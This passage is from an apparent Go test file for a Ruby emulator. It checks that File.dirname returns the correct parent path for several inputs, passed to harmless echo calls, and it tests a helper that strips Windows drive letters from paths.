		{`system("echo", File.dirname("/a/b/"))`, []string{`exec ["echo" "/a"]`}},
		{`system("echo", File.dirname("/a/"))`, []string{`exec ["echo" "/"]`}},
		{`system("echo", File.dirname("///"))`, []string{`exec ["echo" "/"]`}},
		{`system("echo", File.dirname("a/"))`, []string{`exec ["echo" "."]`}},
		{`system("echo", File.dirname("a/b/"))`, []string{`exec ["echo" "a"]`}},
	})
	if got := rubyStripWindowsDrive("D:/x/b/c"); got != "/x/b/c" {
		t.Errorf("rubyStripWindowsDrive(D:/x/b/c) = %q, want /x/b/c", got)
	}
	if got := rubyStripWindowsDrive("/x/b/c"); got != "/x/b/c" {
		t.Errorf("rubyStripWindowsDrive(/x/b/c) = %q, want /x/b/c", got)
	}
}
